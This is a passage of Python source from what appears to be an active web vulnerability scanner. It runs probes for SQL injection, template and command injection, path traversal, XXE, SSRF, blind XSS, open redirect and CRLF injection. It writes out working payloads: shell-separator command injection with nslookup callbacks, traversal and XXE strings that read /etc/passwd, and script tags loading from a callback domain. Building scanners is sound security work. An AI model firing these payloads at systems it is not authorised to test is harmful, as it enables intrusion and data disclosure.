        p = tpl % (a, b)
        for val in (ip.value + p, p):
            r = await c.attack(ip, val)
            if prod in r.text:
                c.report("ssti", ip, val, f"'{p}' evaluated to {prod}: {_snippet(r.text, prod, 60)}", r, "firm")
                return


async def check_cmdi(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod not in c.baseline.text:
        for sep in (";", "|", "||", "&&", "&", "\n"):
            p = f"{sep}echo $(({a}*{b})){sep if sep != chr(10) else ''}"
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"shell arithmetic {a}*{b} = {prod} returned: {_snippet(r.text, prod, 60)}", r, "firm")
                return
        for p in (f"$(echo $(({a}*{b})))", f"`echo $(({a}*{b}))`", f"&set /a {a}*{b}&"):
            r = await c.attack(ip, ip.value + p)
            if prod in r.text:
                c.report("cmdi", ip, ip.value + p, f"{a}*{b} = {prod} returned", r, "firm")
                return
    # (time-based: check_cmdi_time, run later on its own)
    dom = c.oast_new(f"cmdi {ip.label}")
    if dom:
        for p in (f"||nslookup {dom}||", f";nslookup {dom};", f"$(nslookup {dom})", f"`nslookup {dom}`", f"&nslookup {dom}&"):
            await c.attack(ip, ip.value + p)


async def check_traversal(c: Ctx, ip: InsertionPoint) -> None:
    if PASSWD.search(c.baseline.text) or WININI.search(c.baseline.text):
        return
    d = "../" * 8
    payloads: list[tuple[str, bool]] = [
        (d + "etc/passwd", False), ("/etc/passwd", False), ("....//" * 8 + "etc/passwd", False),
        ("..%2f" * 8 + "etc%2fpasswd", True), ("..%252f" * 8 + "etc%252fpasswd", True),
        (d + "etc/passwd%00.png", True), (d + "etc/passwd\x00.png", False),
        ("..\\" * 8 + "windows\\win.ini", False),
    ]
    if "/" in ip.value:   # prefix-preserving: /var/www/images/../../../etc/passwd
        payloads.append((ip.value.rsplit("/", 1)[0] + "/" + d + "etc/passwd", False))
    for p, raw in payloads:
        r = await c.attack(ip, p, raw=raw)
        m = PASSWD.search(r.text) or WININI.search(r.text)
        if m:
            c.report("path-traversal", ip, p, f"file content returned: {_snippet(r.text, m.group(0), 40)}", r, "firm")
            return


async def check_xml(c: Ctx, ip: InsertionPoint) -> None:
    """XXE on XML bodies (ip.kind == 'xml')."""
    body = c.base.body.decode("utf-8", "replace")
    decl = re.match(r"\s*<\?xml[^>]*\?>", body)
    prolog, rest = (decl.group(0), body[decl.end():]) if decl else ("", body)
    nodes = list(re.finditer(r">([^<>\s][^<>]*)<", rest))[:6]
    dom = c.oast_new("xxe (body)")
    for m in nodes:
        for system, kind in (("file:///etc/passwd", "file"),) + (((f"http://{dom}/", "oast"),) if dom else ()):
            doc = prolog + f'<!DOCTYPE bw [<!ENTITY bwx SYSTEM "{system}">]>' + rest[:m.start(1)] + "&bwx;" + rest[m.end(1):]
            r = await c.attack(ip, doc, raw=True)
            if kind == "file":
                hit = PASSWD.search(r.text)
                if hit:
                    c.report("xxe", ip, doc[:300], f"external entity read /etc/passwd: {_snippet(r.text, hit.group(0), 40)}", r, "firm")
                    return


async def check_xinclude(c: Ctx, ip: InsertionPoint) -> None:
    p = '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'
    r = await c.attack(ip, p)
    m = PASSWD.search(r.text)
    if m and not PASSWD.search(c.baseline.text):
        c.report("xinclude", ip, p, f"XInclude read /etc/passwd: {_snippet(r.text, m.group(0), 40)}", r, "firm")


async def check_ssrf(c: Ctx, ip: InsertionPoint) -> None:
    urlish = ip.kind == "header" or URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//", ip.value)
    if not urlish:
        return
    dom = c.oast_new(f"ssrf {ip.label}")
    if dom:
        await c.attack(ip, f"http://{dom}/")
        if ip.kind != "header":
            await c.attack(ip, dom)


async def check_bxss(c: Ctx, ip: InsertionPoint) -> None:
    """Blind / stored XSS: the payload may only run later, in someone else's browser
    (an admin panel, a log viewer). Each payload loads a resource from a unique OAST
    domain; an interaction at the end of the scan is the proof (Burp: stored/blind XSS
    via Collaborator)."""
    if ip.kind == "path":
        return
    dom = c.oast_new(f"bxss {ip.label}")
    if not dom:
        return
    # One request carrying both tags: a stored value is often overwritten by the next
    # probe (last write wins), and a <script> added via innerHTML never loads, so the
    # <img> must travel in the same payload.
    # Protocol-relative URLs: no ':' in the payload, which is a common separator inside
    # values (``user:token`` cookies) and would split the payload apart.
    await c.attack(ip, f"'\"><img src=//{dom}/i><script src=//{dom}/s></script>")


async def check_redirect(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind == "header":
        return
    if not (URLISH_NAMES.search(ip.name) or re.match(r"(?i)^(https?:)?//|^/", ip.value)):
        return
    for p in ("https://bw-redirect.example/", "//bw-redirect.example/", "/\\bw-redirect.example/"):
        r = await c.attack(ip, p)
        loc = r.header("location")
        if r.status and 300 <= r.status < 400 and re.match(r"(?i)^(https?:)?[/\\]{2}bw-redirect\.example", loc):
            c.report("open-redirect-active", ip, p, f"Location: {loc}", r, "firm")
            return


async def check_crlf(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind in ("header", "json", "xml"):
        return
    name = "X-Bw-" + _rand(5)
    for p in (f"%0d%0a{name}:%20injected", f"%0a{name}:%20injected", f"%E5%98%8A%E5%98%8D{name}:%20injected"):
        r = await c.attack(ip, _enc(ip.value) + p, raw=True)
        if r.header(name) == "injected":
            c.report("crlf", ip, ip.value + p, f"response header injected: {name}: injected", r, "firm")
            return


CHECK_FUNCS = {
    "sqli": check_sqli, "xss": check_xss, "ssti": check_ssti, "cmdi": check_cmdi,
    "traversal": check_traversal, "ssrf": check_ssrf, "bxss": check_bxss, "redirect": check_redirect, "crlf": check_crlf,
}


# -- the scan job ---------------------------------------------------------------------------
async def scan_request(job: dict, base: Base, send, report, oast_new) -> None:
    """Scan one base request: baseline, every insertion point through the checks in
    parallel, then the time-based checks one request at a time."""
    b1 = await send(base.url, base.headers, base.body)
    if b1.error:
        job["log"].append(f"baseline failed for {base.url}: {b1.error}")
        return
    b2 = await send(base.url, base.headers, base.body)
    found: set[tuple[str, str]] = set()

    def report_hit(itype, ip, *args, **kwargs):
        found.add((ip.label, itype))
        report(itype, ip, *args, **kwargs)

    ctx = Ctx(base=base, send=send, report=report_hit, oast_new=oast_new, baseline=b1,
              stable=similar(b1, b2), sleep_s=job["sleep_s"], time_checks=job["time_checks"])
    if not ctx.stable:
        job["log"].append(f"unstable response (boolean checks skipped): {base.url}")
    points = insertion_points(base, tuple(job["insertion_points"]), job.get("headers") or ())
    if job.get("points"):
        # Burp "Scan selected insertion point": only the chosen points (by label). Probing
        # neighbouring points too can overwrite a stored value before it is rendered.
        wanted = set(job["points"])
        points = [p for p in points if p.label in wanted]
        if not points:
            job["log"].append(f"none of the selected insertion points exist in {base.url}")
    job["points_total"] += len(points)
    sem = asyncio.Semaphore(job["concurrency"])

    async def one(ip: InsertionPoint) -> None:
        async with sem:
            if job["state"] != "running":
                return
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label}"
            try:
                if ip.kind == "xml":
                    if "xxe" in job["checks"]:
                        await check_xml(ctx, ip)
                else:
                    for name in job["checks"]:
                        if job["state"] != "running":
                            return
                        if name == "xxe":
                            if ip.kind not in ("header", "cookie"):
                                await check_xinclude(ctx, ip)
                            continue
                        if name == "traversal" and ip.kind == "header":
                            continue
                        await CHECK_FUNCS[name](ctx, ip)
                await _run_plugins(job, ctx, ip, report_hit)
            except Exception as exc:  # noqa: BLE001 — one point failing must not stop the scan
                job["log"].append(f"{ip.label}: {type(exc).__name__}: {exc}")
            finally:
                job["points_done"] += 1

    await asyncio.gather(*(one(ip) for ip in points))
    await _scan_timing(job, ctx, [ip for ip in points if ip.kind != "xml"], found)


async def _scan_timing(job: dict, ctx: Ctx, points: list[InsertionPoint], found: set) -> None:
    """Time-based checks, serially, with nothing else of this scan on the wire."""
    names = [n for n in TIME_CHECK_FUNCS if n in job["checks"]]
    if not (ctx.time_checks and names and points) or job["state"] != "running":
        return
    base = ctx.base
    job["current"] = f"{base.method} {urlsplit(base.url).path} · timing baseline"
    samples = []
    for _ in range(TIMING_SAMPLES):
        r = await ctx.send(base.url, base.headers, base.body)
        if r.error:
            job["log"].append(f"timing baseline failed for {base.url}: {r.error} (time-based checks skipped)")
            job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
            return
        samples.append(r.elapsed)
    if timing_too_noisy(samples, ctx.sleep_s):
        job["log"].append(f"latency too noisy for time-based checks on {base.url}: "
                          f"spread {max(samples) - min(samples):.2f}s over {TIMING_SAMPLES} samples (skipped)")
        job["timing_skipped"] = job.get("timing_skipped", 0) + len(points)
        return
    ctx.timing_base = statistics.median(samples)
    for ip in points:
        for name in names:
            if job["state"] != "running":
                return
            if (ip.label, name) in found:
                continue
            job["current"] = f"{base.method} {urlsplit(base.url).path} · {ip.label} · {name} timing"
            try:
                await TIME_CHECK_FUNCS[name](ctx, ip)
            except Exception as exc:  # noqa: BLE001
                job["log"].append(f"{ip.label} ({name} timing): {type(exc).__name__}: {exc}")


class _PluginPoint:
    """plugin_api.ScanPoint for one insertion point (see plugin_api.py)."""

    def __init__(self, ctx: "Ctx", ip: InsertionPoint, plugin, report) -> None:
        self._ctx, self._ip, self._plugin, self._report = ctx, ip, plugin, report
        self.kind, self.name, self.value = ip.kind, ip.name, ip.value
        self.url = ctx.base.url
        self.baseline = ctx.baseline

    async def send(self, value: str, raw: bool = False) -> Resp:
        return await self._ctx.attack(self._ip, value, raw)

    def report(self, issue, resp: Optional[Resp] = None) -> None:
        from blackwall import plugins
        t = plugins.register_issue_type(self._plugin, issue)
        self._report(t, self._ip, issue.detail or "", issue.evidence or "", resp, issue.confidence or "firm")


async def _run_plugins(job: dict, ctx: "Ctx", ip: InsertionPoint, report) -> None:
    from blackwall import plugins
    for p in plugins.active_plugins():
        if job["state"] != "running":
            return
        try:
            await p.active_check(_PluginPoint(ctx, ip, p, report))
        except Exception as exc:  # noqa: BLE001 — a plugin must not stop the scan
            plugins._fail(p, "active_check", exc)
        plugins._flush_logs(p)


def request_key(method: str, url: str, body: bytes, ctype: str) -> str:
    """Same endpoint + same parameter names = same scan target."""
    sp = urlsplit(url)
    names = sorted(k for k, _ in parse_qsl(sp.query, keep_blank_values=True))
    if body and "x-www-form-urlencoded" in ctype:
        names += sorted(k for k, _ in parse_qsl(body.decode("utf-8", "replace"), keep_blank_values=True))
    return f"{method.upper()} {sp.hostname}{sp.path}?{'&'.join(names)}"
